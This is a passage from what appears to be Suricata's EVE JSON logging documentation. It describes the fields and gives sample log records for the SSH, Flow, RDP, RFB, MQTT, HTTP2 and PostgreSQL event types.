     "dest_port": 6881,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:EJJzr49IyhCcKjH+zmkq3FIWIdw=",
     "bittorrent_dht": {
       "transaction_id": "059b",
       "client_version": "4c540010",
       "request_type": "find_node",
       "request": {
         "id": "909f9cbdedf4f7e29e820e3fd5e00a2965450b8a",
         "target": "909f9cbdedf4f7e29e820e3fd5e00a2965450b8a"
       }
     }
   }

.. raw:: html

   </details>

Event type: SSH
----------------

Fields
~~~~~~

* "proto_version": The protocol version transported with the ssh protocol (1.x, 2.x)
* "software_version": The software version used by end user
* "hassh.hash": MD5 of hassh algorithms of client or server
* "hassh.string": hassh algorithms of client or server
* "error": (per direction) unrecoverable parse failure: "invalid_banner" or
  "invalid_record". Present only when the direction failed; a failed
  direction is logged even when it parsed no banner, so the error field
  may be the only content of the direction object.
* "state": (per direction) the state the failure occurred in (banner,
  kex or session). Present only alongside the error field.

Hassh must be enabled in the Suricata config file (set 'app-layer.protocols.ssh.hassh' to 'yes').

Example of SSH logging:

::

  "ssh": {
    "client": {
        "proto_version": "2.0",
        "software_version": "OpenSSH_6.7",
        "hassh": {
            "hash": "ec7378c1a92f5a8dde7e8b7a1ddf33d1",
            "string": "curve25519-sha256,diffie-hellman-group14-sha256,diffie-hellman-group14-sha1,ext-info-c",
        }
     },
    "server": {
        "proto_version": "2.0",
        "software_version": "OpenSSH_6.7",
        "hassh": {
            "hash": "ec7378c1a92f5a8dde7e8b7a1ddf33d1",
            "string": "curve25519-sha256,curve25519-sha256@libssh.org,ecdh-sha2-nistp256",
        }
     }
  }

SSH JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ssh"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ssh"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2022-09-12T12:02:45.007072+0200",
     "flow_id": 1326711236597628,
     "pcap_cnt": 16908835,
     "event_type": "ssh",
     "src_ip": "193.142.146.41",
     "src_port": 60789,
     "dest_ip": "162.0.237.236",
     "dest_port": 2292,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:u7AQVLjCMvaEoIT2evCpdJ43vE0=",
     "ssh": {
       "client": {
         "error": "invalid_banner",
         "state": "banner"
       },
       "server": {
         "proto_version": "2.0",
         "software_version": "OpenSSH_8.9p1"
       }
     }
   }

.. raw:: html

   </details>

.. _eve-format-flow:

Event type: Flow
----------------

Fields
~~~~~~

* "pkts_toserver": total number of packets to server, include bypassed packets
* "pkts_toclient": total number of packets to client
* "bytes_toserver": total bytes count to server
* "bytes_toclient": total bytes count to client
* "bypassed.pkts_toserver": number of bypassed packets to server
* "bypassed.pkts_toclient": number of bypassed packets to client
* "bypassed.bytes_toserver": bypassed bytes count to server
* "bypassed.bytes_toclient": bypassed bytes count to client
* "start": date of start of the flow
* "end": date of end of flow (last seen packet)
* "age": duration of the flow
* "bypass": if the flow has been bypassed, it is set to "local" (internal bypass) or "capture"
* "state": display state of the flow (include "new", "established", "closed", "bypassed")
* "reason": mechanism that did trigger the end of the flow (include "timeout", "forced" and "shutdown")
* "alerted": "true" or "false" depending if an alert has been seen on flow
* "action": "pass" or "drop" depending if flow was PASS'ed or DROP'ed (no present if none)
* "tx_cnt": number of transactions seen in the flow (only present if flow has an application layer)
* "exception_policy": array consisting of exception policies that have been triggered by
  the flow:

    * "target": if an exception policy was triggered, what setting exceptions
      led to this (cf. :ref:`Exception Policy - Specific Settings<eps_settings>`).
    * "policy": if an exception policy was triggered, what policy was applied
      (to the flow or to any packet(s) from it).

Example ::

  "flow": {
    "pkts_toserver": 23,
    "pkts_toclient": 21,
    "bytes_toserver": 4884,
    "bytes_toclient": 7392,
    "bypassed": {
      "pkts_toserver": 10,
      "pkts_toclient": 8,
      "bytes_toserver": 1305,
      "bytes_toclient": 984
    },
    "start": "2019-05-28T23:32:29.025256+0200",
    "end": "2019-05-28T23:35:28.071281+0200",
    "age": 179,
    "bypass": "capture",
    "state": "bypassed",
    "reason": "timeout",
    "alerted": false,
    "action": "pass",
    "exception_policy": [
      {
        "target": "stream_midstream",
        "policy": "pass_flow"
      }
    ]
  }

Flow JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"flow"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"flow"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2019-05-01T18:07:46.278606+0200",
     "flow_id": 43334768406082,
     "event_type": "flow",
     "src_ip": "10.5.1.101",
     "src_port": 49202,
     "dest_ip": "209.141.34.8",
     "dest_port": 80,
     "ip_v": 4,
     "proto": "TCP",
     "app_proto": "http",
     "flow": {
       "pkts_toserver": 90,
       "pkts_toclient": 137,
       "bytes_toserver": 5179,
       "bytes_toclient": 189452,
       "start": "2019-05-01T04:57:28.796521+0200",
       "end": "2019-05-01T04:57:51.824693+0200",
       "age": 23,
       "state": "closed",
       "reason": "timeout",
       "alerted": true,
       "exception_policy": [
         {
           "target": "app_layer_error",
           "policy": "ignore"
         }
       ],
       "tx_cnt": 1
     },
     "metadata": {
       "flowbits": [
         "ET.Zberp",
         "http.dottedquadhost",
         "et.IE7.NoRef.NoCookie",
         "et.MS.XMLHTTP.no.exe.request",
         "et.MS.XMLHTTP.ip.request",
         "ET.vba-jpg-dl",
         "ET.http.binary"
       ]
     },
     "community_id": "1:djB3+GRCyIhqaqURqhtCEOgq2So=",
     "tcp": {
       "tcp_flags": "1f",
       "tcp_flags_ts": "1e",
       "tcp_flags_tc": "1b",
       "syn": true,
       "fin": true,
       "rst": true,
       "psh": true,
       "ack": true,
       "state": "closed",
       "ts_max_regions": 1,
       "tc_max_regions": 1
     }
   }

.. raw:: html

   </details>

Event type: RDP
---------------

Initial negotiations between RDP client and server are stored as transactions and logged.

Each RDP record contains a per-flow incrementing "tx_id" field.

The "event_type" field indicates an RDP event subtype. Possible values:

* "initial_request"
* "initial_response"
* "connect_request"
* "connect_response"
* "tls_handshake"

RDP type: Initial Request
~~~~~~~~~~~~~~~~~~~~~~~~~

The optional "cookie" field is a string identifier the RDP client has chosen to provide.

The optional "flags" field is a list of client directives. Possible values:

* "restricted_admin_mode_required"
* "redirected_authentication_mode_required"
* "correlation_info_present"

RDP type: Initial Response
~~~~~~~~~~~~~~~~~~~~~~~~~~

In the event of a standard initial response:

The "protocol" field is the selected protocol. Possible values:

* "rdp"
* "ssl"
* "hybrid"
* "rds_tls"
* "hybrid_ex"

The optional "flags" field is a list of support server modes. Possible values:

* "extended_client_data"
* "dynvc_gfx"
* "restricted_admin"
* "redirected_authentication"

Alternatively, in the event of an error-indicating initial response:

There will be no "protocol" or "flags" fields.

The "error_code" field will contain the numeric code provided by the RDP server.

The "reason" field will contain a text summary of this code. Possible values:

* "ssl required by server" (error code 0x1)
* "ssl not allowed by server" (error code 0x2)
* "ssl cert not on server" (error code 0x3)
* "inconsistent flags" (error code 0x4)
* "hybrid required by server" (error code 0x5)
* "ssl with user auth required by server" (error code 0x6)

RDP type: Connect Request
~~~~~~~~~~~~~~~~~~~~~~~~~

The optional "channel" field is a list of requested data channel names.

Common channels:

* "rdpdr" (device redirection)
* "cliprdr" (shared clipboard)
* "rdpsnd" (sound)

The optional "client" field is a sub-object that may contain the following:

* "version": RDP protocol version. Possible values are "v4", "v5", "v10.0", "v10.1", "v10.2", "v10.3", "v10.4", "v10.5", "v10.6", "v10.7", "unknown".
* "desktop_width": Numeric desktop width value.
* "desktop_height": Numeric desktop height value.
* "color_depth": Numeric color depth. Possible values are 4, 8, 15, 16, 24.
* "keyboard_layout": Locale identifier name, e.g., "en-US".
* "build": OS and SP level, e.g., "Windows XP", "Windows 7 SP1".
* "client_name": Client computer name.
* "keyboard_type": Possible values are "xt", "ico", "at", "enhanced", "1050", "9140", "jp".
* "keyboard_subtype": Numeric code for keyboard.
* "function_keys": Number of function keys on client keyboard.
* "ime": Input method editor (IME) file name.
* "product_id": Product id string.
* "serial_number": Numeric value.
* "capabilities": List of any of the following: "support_errinfo_pdf", "want_32bpp_session", "support_statusinfo_pdu", "strong_asymmetric_keys", "valid_connection_type", "support_monitor_layout_pdu", "support_netchar_autodetect", "support_dynvc_gfx_protocol", "support_dynamic_time_zone", "support_heartbeat_pdu".
* "id": Client product id string.
* "connection_hint": Possible values are "modem", "low_broadband", "satellite", "high_broadband", "wan", "lan", "autodetect".
* "physical_width": Numeric physical width of display.
* "physical_height": Numeric physical height of display.
* "desktop_orientation": Numeric angle of orientation.
* "scale_factor": Numeric scale factor of desktop.
* "device_scale_factor": Numeric scale factor of display.

RDP type: Connect Response
~~~~~~~~~~~~~~~~~~~~~~~~~~

With this event, the initial RDP negotiation is complete in terms of tracking and logging.

RDP type: TLS Handshake
~~~~~~~~~~~~~~~~~~~~~~~

With this event, the initial RDP negotiation is complete in terms of tracking and logging.

The session will use TLS encryption.

The "x509_serials" field is a list of observed certificate serial numbers, e.g., "16ed2aa0495f259d4f5d99edada570d1".

Examples
~~~~~~~~

RDP logging:

::

  "rdp": {
    "tx_id": 0,
    "event_type": "initial_request",
    "cookie": "A70067"
  }

  "rdp": {
    "tx_id": 1,
    "event_type": "initial_response"
  }

  "rdp": {
    "tx_id": 2,
    "event_type": "connect_request",
    "client": {
      "version": "v5",
      "desktop_width": 1152,
      "desktop_height": 864,
      "color_depth": 15,
      "keyboard_layout": "en-US",
      "build": "Windows XP",
      "client_name": "ISD2-KM84178",
      "keyboard_type": "enhanced",
      "function_keys": 12,
      "product_id": 1,
      "capabilities": [
        "support_errinfo_pdf"
      ],
      "id": "55274-OEM-0011903-00107"
    },
    "channels": [
      "rdpdr",
      "cliprdr",
      "rdpsnd"
    ]
  }

  "rdp": {
    "tx_id": 3,
    "event_type": "connect_response"
  }


RDP logging, with transition to TLS:

::

  "rdp": {
    "tx_id": 0,
    "event_type": "initial_request",
    "cookie": "AWAKECODI"
  }

  "rdp": {
    "tx_id": 1,
    "event_type": "initial_response",
    "server_supports": [
      "extended_client_data"
    ],
    "protocol": "hybrid"
  }

  "rdp": {
    "tx_id": 2,
    "event_type": "tls_handshake",
    "x509_serials": [
      "16ed2aa0495f259d4f5d99edada570d1"
    ]
  }

Event type: RFB
---------------

Fields
~~~~~~

* "server_protocol_version.major", "server_protocol_version.minor": The RFB protocol version offered by the server.
* "client_protocol_version.major", "client_protocol_version.minor": The RFB protocol version agreed by the client.
* "authentication.security_type": Security type agreed upon in the logged transaction, e.g. ``2`` is VNC auth.
* "authentication.vnc.challenge", "authentication.vnc.response": Only available when security type 2 is used. Contains the challenge and response byte buffers exchanged by the server and client as hex strings.
* "authentication.security_result": Result of the authentication process (``OK``, ``FAIL`` or ``TOOMANY``).
* "screen_shared": Boolean value describing whether the client requested screen sharing.
* "framebuffer": Contains metadata about the initial screen setup process. Only available when the handshake completed this far.
* "framebuffer.width", "framebuffer.height": Screen size as offered by the server.
* "framebuffer.name": Desktop name as advertised by the server.
* "framebuffer.pixel_format": Pixel representation information, such as color depth. See RFC6143 (https://tools.ietf.org/html/rfc6143) for details.


Examples
~~~~~~~~

Example of RFB logging, with full VNC style authentication parameters:

::

  "rfb": {
    "server_protocol_version": {
      "major": "003",
      "minor": "007"
    },
    "client_protocol_version": {
      "major": "003",
      "minor": "007"
    },
    "authentication": {
      "security_type": 2,
      "vnc": {
        "challenge": "0805b790b58e967f2b350a0c99de3881",
        "response": "aecb26faeaaa62179636a5934bac1078"
      },
      "security_result": "OK"
    },
    "screen_shared": false,
    "framebuffer": {
      "width": 1280,
      "height": 800,
      "name": "foobar@localhost.localdomain",
      "pixel_format": {
        "bits_per_pixel": 32,
        "depth": 24,
        "big_endian": false,
        "true_color": true,
        "red_max": 255,
        "green_max": 255,
        "blue_max": 255,
        "red_shift": 16,
        "green_shift": 8,
        "blue_shift": 0
      }
    }

Event type: MQTT
----------------

EVE-JSON output for MQTT consists of one object per MQTT transaction, with some common and various type-specific fields.

Transactions
~~~~~~~~~~~~

A single MQTT communication can consist of multiple messages that need to be exchanged between broker and client.
For example, some actions at higher QoS levels (> 0) usually involve a combination of requests and acknowledgement
messages that are linked by a common identifier:

   * ``CONNECT`` followed by ``CONNACK``
   * ``PUBLISH`` followed by ``PUBACK`` (QoS 1) or ``PUBREC``/``PUBREL``/``PUBCOMP`` (QoS 2)
   * ``SUBSCRIBE`` followed by ``SUBACK``
   * ``UNSUBSCRIBE`` followed by ``UNSUBACK``

The MQTT parser merges individual messages into one EVE output item if they belong to one transaction. In such cases,
the source and destination information (IP/port) reflect the direction of the initial request, but contain messages
from both sides.

Example for a PUBLISH at QoS 2:

::

  {
    "timestamp": "2020-05-19T18:00:39.016985+0200",
    "flow_id": 1454127794305760,
    "pcap_cnt": 65,
    "event_type": "mqtt",
    "src_ip": "0000:0000:0000:0000:0000:0000:0000:0001",
    "src_port": 60105,
    "dest_ip": "0000:0000:0000:0000:0000:0000:0000:0001",
    "dest_port": 1883,
    "proto": "TCP",
    "mqtt": {
      "publish": {
        "qos": 2,
        "retain": false,
        "dup": false,
        "topic": "house/bulbs/bulb1",
        "message_id": 3,
        "message": "OFF"
      },
      "pubrec": {
        "qos": 0,
        "retain": false,
        "dup": false,
        "message_id": 3
      },
      "pubrel": {
        "qos": 1,
        "retain": false,
        "dup": false,
        "message_id": 3
      },
      "pubcomp": {
        "qos": 0,
        "retain": false,
        "dup": false,
        "message_id": 3
      }
    }
  }

Note that some message types (aka control packet types), such as ``PINGREQ`` and ``PINGRESP``, have no type-specific
data, nor do they have information that facilitate grouping into transactions. These will be logged as single items
and only contain the common fields listed below.


Common fields
~~~~~~~~~~~~~

Common fields from the MQTT fixed header:

* "\*.qos": Quality of service level for the message, integer between 0 and 2.
* "\*.retain": Boolean value of the MQTT 'retain' flag.
* "\*.dup": Boolean value of the MQTT 'dup' (duplicate) flag.

MQTT CONNECT fields
~~~~~~~~~~~~~~~~~~~

* "connect.protocol_string": Protocol string as defined in the spec, e.g. ``MQTT`` (MQTT 3.1.1 and later) or ``MQIsdp`` (MQTT 3.1).
* "connect.protocol_version": Protocol version as defined in the specification:

   * protocol version ``3``: MQTT 3.1
   * protocol version ``4``: MQTT 3.1.1
   * protocol version ``5``: MQTT 5.0

* "connect.flags.username", "connect.flags.password":  Set to `true` if credentials are submitted with the connect request.
* "connect.flags.will": Set to `true` if a will is set.
* "connect.flags.will_retain": Set to `true` if the will is to be retained on the broker.
* "connect.will.clean_session": Set to `true` if the connection is to made with a clean session.
* "connect.client_id": Client ID string submitted my the connecting client.
* "connect.username", "connect.password":  User/password authentication credentials submitted with the connect request. Passwords are only logged when the corresponding configuration setting is enabled (``mqtt.passwords: yes``).
* "connect.will.topic": Topic to publish the will message to.
* "connect.will.message": Message to be published on connection loss.
* "connect.will.properties": (Optional, MQTT 5.0) Will properties set on this request. See `3.1.3.2 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901060>`_ for more information on will properties.
* "connect.properties": (Optional, MQTT 5.0) CONNECT properties set on this request. See `3.1.2.11 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901046>`_ for more information on CONNECT properties.

Example of MQTT CONNECT logging:

::

  "connect": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "protocol_string": "MQTT",
    "protocol_version": 5,
    "flags": {
      "username": true,
      "password": true,
      "will_retain": false,
      "will": true,
      "clean_session": true
    },
    "client_id": "client",
    "username": "user",
    "password": "pass",
    "will": {
      "topic": "willtopic",
      "message": "willmessage",
      "properties": {
        "content_type": "mywilltype",
        "correlation_data": "3c32aa4313b3e",
        "message_expiry_interval": 133,
        "payload_format_indicator": 144,
        "response_topic": "response_topic1",
        "user_properties": [{"key": "userprop", "value": "uservalue"}],
        "will_delay_interval": 200
      }
    },
    "properties": {
      "maximum_packet_size": 11111,
      "receive_maximum": 222,
      "session_expiry_interval": 555,
      "topic_alias_maximum": 666,
      "user_properties": [{"key": "userprop1", "value": "userval1"}, {"key": "userprop2", "value": "userval2"}]
    }
  }

MQTT CONNACK fields
~~~~~~~~~~~~~~~~~~~

* "connack.session_present": Set to `true` if a session is continued on connection.
* "connack.return_code": Return code/reason code for this reply. See `3.2.2.2 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901079>`_ for more information on these codes.
* "connect.properties": (Optional, MQTT 5.0) CONNACK properties set on this request. See `3.2.2.3 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901080>`_ for more information on CONNACK properties.

Example of MQTT CONNACK logging:

::

  "connack": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "session_present": false,
    "return_code": 0,
    "properties": {
      "topic_alias_maximum": 10
    }
  }

MQTT PUBLISH fields
~~~~~~~~~~~~~~~~~~~

* "publish.topic": Topic this message is published to.
* "publish.message_id": (Only present if QOS level > 0) Message ID for this publication.
* "publish.message": Message to be published.
* "publish.properties": (Optional, MQTT 5.0) PUBLISH properties set on this request. See `3.3.2.3 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901109>`_ for more information on PUBLISH properties.

Example of MQTT PUBLISH logging:

::

  "publish": {
    "qos": 1,
    "retain": false,
    "dup": false,
    "topic": "topic",
    "message_id": 1,
    "message": "baa baa sheep",
    "properties": {
      "content_type": "mytype",
      "correlation_data": "3c32aa4313b3e",
      "message_expiry_interval": 77,
      "payload_format_indicator": 88,
      "response_topic": "response_topic1",
      "topic_alias": 5,
      "user_properties": [{"key": "userprop", "value":"userval"}]
    }
  }

MQTT PUBACK/PUBREL/PUBREC/PUBCOMP fields
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

* "[puback|pubrel|pubrec|pubcomp].message_id": Original message ID this message refers to.
* "[puback|pubrel|pubrec|pubcomp].reason_code": Return code/reason code for this reply. See the spec for more information on these codes.
* "[puback|pubrel|pubrec|pubcomp].properties": (Optional, MQTT 5.0) Properties set on this request. See the spec for more information on these properties.

Example of MQTT PUBACK/PUBREL/PUBREC/PUBCOMP logging:

::

  "puback": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "message_id": 1,
    "reason_code": 16
  }

MQTT SUBSCRIBE fields
~~~~~~~~~~~~~~~~~~~~~

* "subscribe.message_id": (Only present if QOS level > 0) Message ID for this subscription.
* "subscribe.topics": Array of pairs describing the subscribed topics:

  * "subscribe.topics[].topic": Topic to subscribe to.
  * "subscribe.topics[].qos": QOS level to apply for when subscribing.

* "subscribe.properties": (Optional, MQTT 5.0) SUBSCRIBE properties set on this request. See `3.8.2.1 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901164>`_ for more information on SUBSCRIBE properties.

Example of MQTT SUBSCRIBE logging:

::

  "subscribe": {
    "qos": 1,
    "retain": false,
    "dup": false,
    "message_id": 1,
    "topics": [
      {
        "topic": "topicX",
        "qos": 0
      },
      {
        "topic": "topicY",
        "qos": 0
      }
    ]
  }

MQTT SUBACK fields
~~~~~~~~~~~~~~~~~~

* "suback.message_id": Original message ID this message refers to.
* "suback.qos_granted": Array of QOS levels granted for the subscribed topics, in the order of the original request.
* "suback.properties": (Optional, MQTT 5.0) SUBACK properties set on this request. See `3.9.2.1 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901174>`_ for more information on SUBACK properties.

Example of MQTT SUBACK logging:

::

  "suback": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "message_id": 1,
    "qos_granted": [
      0,
      0
    ]
  }

MQTT UNSUBSCRIBE fields
~~~~~~~~~~~~~~~~~~~~~~~

* "unsubscribe.message_id": (Only present if QOS level > 0) Message ID for this unsubscribe action.
* "unsubscribe.topics": Array of topics to be unsubscribed from.
* "unsubscribe.properties": (Optional, MQTT 5.0) UNSUBSCRIBE properties set on this request. See `3.10.2.1 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901182>`_ for more information on UNSUBSCRIBE properties.

Example of MQTT UNSUBSCRIBE logging:

::

  "unsubscribe": {
    "qos": 1,
    "retain": false,
    "dup": false,
    "message_id": 1,
    "topics": [
      "topicX",
      "topicY"
    ]
  }

MQTT UNSUBACK fields
~~~~~~~~~~~~~~~~~~~~

* "unsuback.message_id": Original message ID this message refers to.

Example of MQTT UNSUBACK logging:

::

  "unsuback": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "message_id": 1
  }

MQTT AUTH fields (MQTT 5.0)
~~~~~~~~~~~~~~~~~~~~~~~~~~~

* "auth.reason_code": Return code/reason code for this message. See `3.15.2.1 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901220>`_ for more information on these codes.
* "auth.properties": (Optional, MQTT 5.0) Properties set on this request. See `3.15.2.2 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901221>`_ for more information on these properties.

Example of MQTT AUTH logging:

::

  "auth": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "reason_code": 16
  }

MQTT DISCONNECT fields
~~~~~~~~~~~~~~~~~~~~~~

* "auth.reason_code": (Optional) Return code/reason code for this message. See `3.14.2.1 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901208>`_ for more information on these codes.
* "auth.properties": (Optional, MQTT 5.0) Properties set on this request. See `3.14.2.2 in the spec <https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901209>`_ for more information on DISCONNECT properties.

Example of MQTT DISCONNECT logging:

::

  "disconnect": {
    "qos": 0,
    "retain": false,
    "dup": false,
    "reason_code": 4,
    "properties": {
      "session_expiry_interval": 122,
    }
  }

Truncated MQTT data
~~~~~~~~~~~~~~~~~~~

Messages exceeding the maximum message length limit (config setting ``app-layer.protocols.mqtt.max-msg-length``)
will not be parsed entirely to reduce the danger of denial of service issues. In such cases, only reduced
metadata will be included in the EVE-JSON output. Furthermore, since no message ID is parsed, such messages
can not be placed into transactions, hence, they will always appear as a single transaction.

These truncated events will -- besides basic communication metadata -- only contain the following
fields:

* "truncated": Set to `true` if the entry is truncated.
* "skipped_length": Size of the original message.

Example of a truncated MQTT PUBLISH message (with 10000 being the maximum length):

::

  {
    "timestamp": "2020-06-23T16:25:48.729785+0200",
    "flow_id": 1872904524326406,
    "pcap_cnt": 107,
    "event_type": "mqtt",
    "src_ip": "0000:0000:0000:0000:0000:0000:0000:0001",
    "src_port": 53335,
    "dest_ip": "0000:0000:0000:0000:0000:0000:0000:0001",
    "dest_port": 1883,
    "proto": "TCP",
    "mqtt": {
      "publish": {
        "qos": 0,
        "retain": false,
        "dup": false,
        "truncated": true,
        "skipped_length": 100011
      }

MQTT JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"mqtt"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"mqtt"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2023-10-12T22:23:59.520883+0200",
     "flow_id": 1226828478941244,
     "pcap_cnt": 20282561,
     "event_type": "mqtt",
     "src_ip": "10.10.10.113",
     "src_port": 64882,
     "dest_ip": "54.146.113.169",
     "dest_port": 1883,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:g1gEKVwk0gWQ/ciK/Pkgihjtv/8=",
     "mqtt": {
       "publish": {
         "qos": 1,
         "retain": true,
         "dup": false,
         "topic": "1238163500212736",
         "message_id": 52898,
         "message": "FAAXADkADAAKAOcH"
       },
       "puback": {
         "qos": 0,
         "retain": false,
         "dup": false,
         "message_id": 52898,
         "reason_code": 16
       }
     }
   }

.. raw:: html

   </details>

Event type: HTTP2
-----------------

Fields
~~~~~~

There are the two fields "request" and "response" which can each contain the same set of fields :
* "settings": a list of settings with "name" and "value"
* "headers": a list of headers with either "name" and "value", or "table_size_update", or "error" if any
* "error_code": the error code from GOAWAY or RST_STREAM, which can be "NO_ERROR"
* "priority": the stream priority.


Examples
~~~~~~~~

Example of HTTP2 logging, of a settings frame:

::

  "http2": {
    "request": {
      "settings": [
        {
          "settings_id": "SETTINGSMAXCONCURRENTSTREAMS",
          "settings_value": 100
        },
        {
          "settings_id": "SETTINGSINITIALWINDOWSIZE",
          "settings_value": 65535
        }
      ]
    },
    "response": {}
  }

Example of HTTP2 logging, of a request and response:

::

  "http2": {
    "request": {
      "headers": [
        {
          "name": ":authority",
          "value": "localhost:3000"
        },
        {
          "name": ":method",
          "value": "GET"
        },
        {
          "name": ":path",
          "value": "/doc/manual/html/index.html"
        },
        {
          "name": ":scheme",
          "value": "http"
        },
        {
          "name": "accept",
          "value": "*/*"
        },
        {
          "name": "accept-encoding",
          "value": "gzip, deflate"
        },
        {
          "name": "user-agent",
          "value": "nghttp2/0.5.2-DEV"
        }
      ]
    },
    "response": {
      "headers": [
        {
          "name": ":status",
          "value": "200"
        },
        {
          "name": "server",
          "value": "nghttpd nghttp2/0.5.2-DEV"
        },
        {
          "name": "content-length",
          "value": "22617"
        },
        {
          "name": "cache-control",
          "value": "max-age=3600"
        },
        {
          "name": "date",
          "value": "Sat, 02 Aug 2014 10:50:25 GMT"
        },
        {
          "name": "last-modified",
          "value": "Sat, 02 Aug 2014 07:58:59 GMT"
        }
      ]
    }
  }

Event type: PGSQL
-----------------

PGSQL eve-logs reflect the bidirectional nature of the protocol transactions.
Each PGSQL event lists at most one "Request" message field and one or more
"Response" messages.

The PGSQL parser merges individual messages into one EVE output item if they
belong to the same transaction. In such cases, the source and destination
information (IP/port) reflect the direction of the initial request, but contain
messages from both sides.

Example of ``pgsql`` event for a SimpleQuery transaction complete with request
with a ``SELECT`` statement and its response::

  {
    "timestamp": "2021-11-24T16:56:24.403417+0000",
    "flow_id": 1960113262002448,
    "pcap_cnt": 780,
    "event_type": "pgsql",
    "src_ip": "172.18.0.1",
    "src_port": 54408,
    "dest_ip": "172.18.0.2",
    "dest_port": 5432,
    "proto": "TCP",
    "pgsql": {
      "tx_id": 4,
      "request": {
        "simple_query": "select * from rule limit 5000;"
      },
      "response": {
        "field_count": 7,
        "data_rows": 5000,
        "data_size": 3035751,
        "command_completed": "SELECT 5000"
      }
    }
  }

While on the wire PGSQL messages follow basically two types (startup messages
and regular messages), those may have different subfields and/or meanings, based
on the message type. Messages are logged based on their type and relevant fields.

We list a few possible message types and what they mean in Suricata. For more
details on message types and formats as well as what each message and field mean
for PGSQL, check `PostgreSQL's official documentation <https://www.postgresql.org
/docs/14/protocol-message-formats.html>`_.

Fields
~~~~~~

* "tx_id": internal transaction id.
* "request":  each PGSQL transaction may have up to one request message. The
  possible messages will be described in another section.
* "response": even when there are several "Response" messages, there is one
  ``response`` field that summarizes all responses for that transaction. The
  possible messages will be described in another section.

Request Messages
~~~~~~~~~~~~~~~~

Requests are sent by the frontend (client), which would be the source of a pgsql
flow. Some of the possible request messages are:

* "startup_message": message sent to start a new PostgreSQL connection
* "password": if password output for PGSQL is enabled in suricata.yaml,
  carries the password sent during Authentication phase
* "password_redacted": set to true in case there is a password message, but its
  logging is disabled
* "simple_query": issued SQL command during simple query subprotocol. PostgreSQL
  identifies specific sets of commands that change the set of expected messages
  to be exchanged as subprotocols.
* ``"message": "cancel_request"``: sent after a query, when the frontend
  attempts to cancel said query. This message is sent over a different port,
  thus bring shown as a different flow. It has no direct answer from the
  backend, but if successful will lead to an ``ErrorResponse`` in the
  transaction where the query was sent.
* "message": requests which do not have meaningful payloads are logged like this,
  where the field value is the message type
* "copy_data_in": object. Part of the CopyIn subprotocol, consolidated data
  resulting from a ``Copy From Stdin`` query
* "copy_done": string. Similar to ``command_completed`` but sent after the
  frontend finishes sending a batch of ``CopyData`` messages

There are several different authentication messages possible, based on selected
authentication method. (e.g. the SASL authentication will have a set of
authentication messages different from when ``md5`` authentication is chosen).

Response Messages
~~~~~~~~~~~~~~~~~

Responses are sent by the backend (server), which would be the destination of a
pgsql flow. Some of the possible request messages are:

* "authentication_sasl_final": final SCRAM ``server-final-message``, as explained
  at https://www.postgresql.org/docs/14/sasl-authentication.html#SASL-SCRAM-SHA-256
* "message": Backend responses which do not have meaningful payloads are logged
  like this, where the field value is the message type
* "error_response"
* "notice_response"
* "notification_response"
* "authentication_md5_password": a string with the ``md5`` salt value
* "parameter_status": logged as an array
* "backend_key_data"
* "data_rows": integer. When one or many ``DataRow`` messages are parsed, the
  total returned rows
* "data_size": in bytes. When one or many ``DataRow`` messages are parsed, the
  total size in bytes of the data returned
* "command_completed": string. Informs the command just completed by the backend
* "copy_in_response": object. Indicates the beginning of a CopyIn mode, shows
  how many columns will be copied from STDIN (``columns`` field)
* "copy_out_response": object. Indicates the beginning of a CopyTo mode, shows
  how many columns will be copied to STDOUT (``columns`` field)
* "copy_data_out": object. Consolidated data on the CopyData sent by the backend
  in a CopyOut transaction
